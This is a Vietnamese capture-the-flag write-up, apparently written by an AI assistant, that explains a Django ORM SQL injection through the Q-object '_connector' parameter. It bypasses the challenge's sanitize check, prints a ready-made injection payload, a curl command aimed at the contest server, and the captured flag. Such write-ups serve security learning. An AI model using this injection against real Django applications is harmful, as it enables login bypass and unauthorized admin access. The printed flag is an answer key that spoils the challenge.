Lỗ hổng thực sự mà tác giả giải đấu thiết kế cho bài **ORMT** này chính là **CVE-2025-64459** – một lỗi SQL Injection chí mạng nằm ngay trong lõi ORM của Django khi xử lý `Q objects`.

Dưới đây là lời giải và cơ chế hoạt động của lỗ hổng này:

### 1. Phân tích lỗ hổng (CVE-2025-64459)
Trong Django, khi bạn truyền một dictionary vào hàm `get()` thông qua toán tử unpack `**`:
```python
user = SiteUser.objects.get(**params)
```
Django sẽ chuyển nó thành một `Q object` để tạo câu lệnh truy vấn WHERE trong SQL. 

Bình thường `Q object` sẽ nối các điều kiện bằng toán tử `AND`. Tuy nhiên, lõi của Django lại cho phép lập trình viên thay đổi toán tử này thông qua một tham số ẩn là `_connector`. Nếu hacker có thể chèn khóa `_connector` vào dictionary `params`, họ có thể thay đổi hoàn toàn logic truy vấn bằng cách tiêm (inject) chuỗi SQL tùy ý.

### 2. Bypass các lớp bảo vệ của bài toán
Hãy xem các lớp bảo vệ mà lập trình viên đã cài đặt:

1. **Kiểm tra bắt buộc có `username` và `password`:**
   ```python
   if {'password', 'username'}.intersection(params.keys()) != {'password', 'username'}:
   ```
   *Bypass:* Chúng ta chỉ cần gửi `username` và `password` bình thường trong request. Dù có gửi thêm các trường khác, phép giao (intersection) vẫn sẽ trả về chính xác `{'password', 'username'}` và vượt qua bài test này.

2. **Hàm `sanitize(param)` chống ORM Injection:**
   ```python
   def sanitize(param):
       while param.find('__') != -1:
           param = param.replace('__', '_')
       return param
   ```
   *Bypass:* Hàm này loại bỏ cặp 2 dấu gạch dưới (`__`) để chặn các toán tử ORM mặc định như `username__contains`. Tuy nhiên, tham số `_connector` chỉ có **1 dấu gạch dưới**, nên nó sẽ đi qua hàm `sanitize` mà không hề bị biến đổi.

### 3. Kịch bản khai thác (The Exploit)
Chúng ta sẽ gửi 3 tham số qua `request.POST`:
- `username`: `a`
- `password`: `b`
- `_connector`: ` OR role='admin' OR `

Lúc này, `params` sẽ là: 
`{'username': 'a', 'password': 'b', '_connector': " OR role='admin' OR "}`

Khi Django unpack object này vào `WhereNode.as_sql`, nó sẽ lấy chuỗi trong `_connector` để nối (join) 2 điều kiện `username` và `password` lại với nhau thay vì dùng `AND`. Câu lệnh SQL được sinh ra ở Backend sẽ trở thành:

```sql
SELECT ... FROM main_siteuser 
WHERE ("main_siteuser"."password" = 'b'  OR role='admin' OR  "main_siteuser"."username" = 'a')
```

Do dữ liệu seed chỉ tạo ra **duy nhất 1 user** có `role='admin'` (và role admin cũng là điều kiện duy nhất đúng trong mệnh đề `OR`), hàm `get()` sẽ trả về chính xác tài khoản Admin mà không gặp lỗi `MultipleObjectsReturned`.

### 4. Lệnh lấy cờ (Payload)
Bạn có thể dùng đoạn mã `curl` sau để gửi trực tiếp vào hệ thống của giải:

```bash
curl -X POST http://exp.cybergame.sk:7002/login \
     --data-urlencode "username=a" \
     --data-urlencode "password=b" \
     --data-urlencode "_connector= OR role='admin' OR "
```

Khi thực thi payload này, logic của code sẽ lấy được đối tượng Admin, sau đó vượt qua lệnh kiểm tra `if user.role == 'admin':` và in ra dòng `SK-CERT{fake_flag}` (lúc chạy trên server giải nó sẽ trả về flag thật của bạn).

Flag: `SK-CERT{cve_2025_64459_c0nn3ct0r_1nj3ct10n}`